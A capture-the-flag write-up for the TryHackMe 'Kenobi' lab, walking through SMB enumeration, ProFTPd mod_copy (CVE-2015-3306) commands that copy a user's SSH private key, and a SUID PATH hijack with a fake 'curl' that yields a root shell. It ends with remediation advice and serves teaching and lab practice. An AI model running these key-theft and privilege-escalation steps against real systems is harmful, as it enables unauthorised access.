# TryHackMe — Kenobi

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Date** | 2026-12-21 |
| **Skills** | SMB enumeration, ProFTPd `mod_copy` file copy (CVE-2015-3306), SSH private-key theft, SUID binary PATH hijacking |

> Flags are redacted, following TryHackMe's write-up guidelines.

## Summary

An anonymous SMB share leaks a `log.txt` that reveals **kenobi's SSH private key** was generated with **no passphrase** at `/home/kenobi/.ssh/id_rsa`, and that ProFTPd runs as the `kenobi` user. ProFTPd 1.3.5 is vulnerable to **`mod_copy` (CVE-2015-3306)**, which copies files on the server **without authentication**. Copy the private key into a readable location, retrieve it, and SSH in as kenobi. Root comes from a custom **SUID binary (`/usr/bin/menu`) that calls system commands by name**, so a **PATH hijack** runs attacker code as root.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -Pn -oN ports.txt <TARGET>
sudo nmap -p <ports> -sV -sC -Pn -oN services.txt <TARGET>
```

| Port | Service | Notes |
|---|---|---|
| 21 | ProFTPD 1.3.5 | Not in the first list — scanned separately once the log pointed at FTP |
| 22 | OpenSSH 8.2p1 | Key-based login likely |
| 80 | Apache 2.4.41 | `robots.txt` → `/admin.html` (dead end) |
| 111 / 2049 / mountd | rpcbind + NFS | Network file shares |
| 139 / 445 | Samba | SMB shares |

The web (robots.txt, admin.html) led nowhere — a deliberate distraction. SMB and NFS are the real surface.

## 2. SMB enumeration → the log

An **anonymous** SMB share is readable:

```bash
smbclient //<TARGET>/anonymous
smb: \> ls          # log.txt
smb: \> get log.txt
```

`log.txt` is the output of an `ssh-keygen` run plus the ProFTPd/Samba configs. Two things matter:

- An SSH keypair was generated at **`/home/kenobi/.ssh/id_rsa`** with an **empty passphrase**. If that file can be read, it's a password-less login as kenobi.
- The ProFTPd config runs as **`User kenobi`**, and the `[anonymous]` SMB share maps to **`/home/kenobi/share`**.

## 3. ProFTPd mod_copy (CVE-2015-3306)

```bash
nmap -p21 -sV <TARGET>     # ProFTPD 1.3.5
searchsploit proftpd 1.3.5 # mod_copy
```

`mod_copy` adds two FTP commands, **`SITE CPFR`** (copy from) and **`SITE CPTO`** (copy to), that copy files **on the server without logging in**. You don't execute code — you move a file you can't read into a place you can.

Since ProFTPd runs as `kenobi`, it can read the private key and write into kenobi's own `share` directory — which is exposed over SMB. Copy the key there:

```bash
nc <TARGET> 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /home/kenobi/share/id_rsa
# 350 ... / 250 Copy successful
```

> The common walkthrough mounts the NFS export (`/var`) and copies the key to `/var/tmp` instead. Copying to the SMB-exposed `/home/kenobi/share` is an equivalent route that works because ProFTPd runs as kenobi and that directory is served over SMB — one less service to touch.

Retrieve it over SMB and log in:

```bash
smbclient //<TARGET>/anonymous -c 'get id_rsa'
chmod 600 id_rsa
ssh -i id_rsa kenobi@<TARGET>     # user flag in kenobi's home
```

## 4. Privilege escalation — SUID PATH hijack

```bash
find / -perm -4000 -type f 2>/dev/null
```

Among the normal results, one stands out: **`/usr/bin/menu`**. It's a custom binary, so it won't be in GTFOBins — run it and inspect it:

```bash
/usr/bin/menu            # a small menu that runs status/kernel/network checks
strings /usr/bin/menu    # shows it calls: curl, uname -r, ifconfig
```

The binary calls those commands **by name, not by full path** (`curl`, not `/usr/bin/curl`). Combined with the SUID-root bit, that's a **PATH hijack**: put a directory I control at the front of `$PATH`, with a fake `curl` in it, and the SUID binary runs my version as root.

```bash
cd /tmp
echo '/bin/sh' > curl
chmod 777 curl
export PATH=/tmp:$PATH
/usr/bin/menu            # pick the option that runs curl -> root shell
id                       # uid=0(root)
```

The root flag is in `/root/root.txt`.

## Attack chain

```
nmap → SMB anonymous share → log.txt
     → kenobi SSH key at /home/kenobi/.ssh/id_rsa (no passphrase), ProFTPd runs as kenobi
     → ProFTPd 1.3.5 mod_copy (CVE-2015-3306): SITE CPFR/CPTO → copy key to /home/kenobi/share
     → smbclient get id_rsa → ssh -i → kenobi → user.txt
     → SUID /usr/bin/menu calls commands by name → PATH hijack (fake curl) → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Sensitive log on an anonymous SMB share | Don't expose anonymous shares; keep key-generation logs off shared paths |
| SSH key generated with no passphrase | Protect private keys with a passphrase |
| ProFTPd 1.3.5 `mod_copy` unauthenticated copy | Patch/upgrade ProFTPd; disable `mod_copy` |
| SUID binary calling commands by name | Call binaries by absolute path, sanitise `PATH`, and avoid SUID on wrapper programs |

## Lessons learned

- **The web was a decoy.** robots.txt/admin.html gave nothing; the path was through SMB + FTP + NFS.
- **Read the leaked log fully.** It named the key location, that it had no passphrase, and that ProFTPd runs as kenobi — the whole foothold.
- **mod_copy copies, it doesn't exec.** `SITE CPFR`/`CPTO` move a file you can't read into a place you can; then any readable service (SMB here, NFS in the usual route) retrieves it.
- **Custom SUID → read it, don't GTFOBins it.** `strings` showed `menu` calls `curl`/`uname`/`ifconfig` by name.
- **PATH hijack (again, after Wonderland).** A SUID binary calling a command by name = drop a fake binary of that name, prepend its dir to `$PATH`, run the SUID → root.
